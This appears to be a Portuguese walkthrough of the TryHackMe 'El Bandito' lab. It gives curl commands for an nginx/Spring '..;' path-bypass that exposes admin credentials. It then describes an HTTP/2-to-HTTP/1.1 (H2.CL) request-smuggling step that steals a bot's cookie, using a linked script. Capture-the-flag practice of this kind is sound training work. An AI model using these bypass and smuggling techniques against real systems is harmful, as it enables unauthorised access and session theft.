# El Bandito

Guia da sala [El Bandito](https://tryhackme.com/room/elbandito), um Challenge Hard do módulo HTTP Request Smuggling. Use a Kali local conectada à VPN do TryHackMe e inicie somente a Lab Machine da sala. Substitua `<IP>` pelo endereço exibido na sua instância; a AttackBox não é necessária.

## 1. Mapear a aplicação na porta 8080

Confirme que a porta 8080 responde e examine a página inicial. O serviço expõe uma aplicação Spring Boot. A rota `/mappings` ajuda a identificar os caminhos disponíveis e os pontos protegidos. Compare a resposta de uma rota administrativa acessada diretamente com a mesma rota precedida pelo segmento `x/..;`.

```bash
nmap -Pn -sT -sV -p 8080 <IP>
curl -i "http://<IP>:8080/"
curl -i "http://<IP>:8080/mappings"
curl -i "http://<IP>:8080/admin-flag"
```

## 2. Explorar a diferença de interpretação do caminho

O Nginx e o Spring Boot interpretam o segmento `..;` de maneiras diferentes. O caminho com esse segmento passa pela restrição aplicada à rota direta e alcança os endpoints administrativos. Use `--path-as-is` para que o cliente HTTP envie o caminho exatamente como foi escrito:

```bash
curl -i --path-as-is "http://<IP>:8080/x/..;/admin-creds"
curl -i --path-as-is "http://<IP>:8080/x/..;/admin-flag"
```

Anote as credenciais devolvidas por `/admin-creds` para as próximas etapas. A segunda rota revela a primeira flag. Se a resposta bruta exibir um apóstrofo como `\'`, a barra é um escape da representação: envie o apóstrofo sem a barra no campo de resposta do TryHackMe. Confira que a primeira pergunta foi aceita antes de avançar.

Resposta da primeira pergunta: `THM{:::...}`.

## 3. Autenticar no segundo serviço

Use o usuário e a senha encontrados em `/admin-creds` para fazer `POST /login` no serviço TLS da porta 80. A resposta `302` aponta para `/messages` e entrega um cookie `session`; anote somente o valor desse cookie. O `-k` abaixo aceita o certificado do laboratório temporário.

```bash
curl -sSki \
  --data-urlencode 'username=<USUARIO_OBTIDO_EM_ADMIN_CREDS>' \
  --data-urlencode 'password=<SENHA_OBTIDA_EM_ADMIN_CREDS>' \
  'https://<IP>:80/login'
```

Verifique a leitura das mensagens com a sessão obtida. Antes de montar o payload, o retorno normal de `/getMessages` oferece uma referência para comparar com as respostas seguintes:

```bash
curl -sSk -H 'Host: bandito.public.thm' \
  -b 'session=<VALOR_DO_COOKIE>' 'https://<IP>:80/getMessages'
```

## 4. Dessincronizar HTTP/2 e HTTP/1.1

O [script H2.CL](scripts/el_bandito_h2cl.py) faz um `POST /` em HTTP/2 com `Content-Length: 4`, mas envia no quadro DATA `test` seguido de outro pedido, `POST /send_message HTTP/1.1`. O pedido interno usa o cookie da sua sessão e envia `data=Hi`. O limite do corpo interno cria a diferença de enquadramento que permite capturar bytes de uma requisição posterior. O script pede o cookie sem eco no terminal; a dependência Python é `hpack` (pacote `python3-hpack` na Kali).

Teste primeiro com `Content-Length: 7` e uma espera curta. Depois consulte `/getMessages`: a mensagem `Hi` confirma que o pedido interno foi processado. Se não aparecer, confira a VPN, o cookie, o IP e a negociação HTTP/2 antes de repetir.

```bash
python3 scripts/el_bandito_h2cl.py --host <IP> \
  --capture-bytes 7 --hold-seconds 2
curl -sSk -H 'Host: bandito.public.thm' \
  -b 'session=<VALOR_DO_COOKIE>' 'https://<IP>:80/getMessages'
```

Em seguida, repita com `Content-Length: 730` e mantenha a conexão aberta por 120 segundos. **Não faça outras requisições à porta 80 durante essa espera**: o próximo pedido incorporado ao corpo deve ser o do bot, não uma consulta sua. Após o script terminar, consulte novamente `/getMessages`.

```bash
python3 scripts/el_bandito_h2cl.py --host <IP> \
  --capture-bytes 730 --hold-seconds 120
curl -sSk -H 'Host: bandito.public.thm' \
  -b 'session=<VALOR_DO_COOKIE>' 'https://<IP>:80/getMessages'
```

A mensagem capturada começa como `HiGET /access HTTP/1.1` e inclui um cabeçalho `Cookie` com `flag=THM{...}`. Extraia somente o valor de `flag` e envie-o na segunda pergunta. Ao terminar, desligue a Lab Machine e descarte o cookie de sessão.

Resposta da segunda pergunta: `THM{¡!¡...}`.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | Whats the first web flag? | `THM{:::...}` |
| 1 | 2 | Whats the second web flag? | `THM{¡!¡...}` |

## Arquivos auxiliares

- [el_bandito_h2cl.py](scripts/el_bandito_h2cl.py) - envia o pedido H2.CL com IP variável, vhost da sala e tamanho do corpo interno configurável; solicita o cookie de sessão sem exibi-lo.
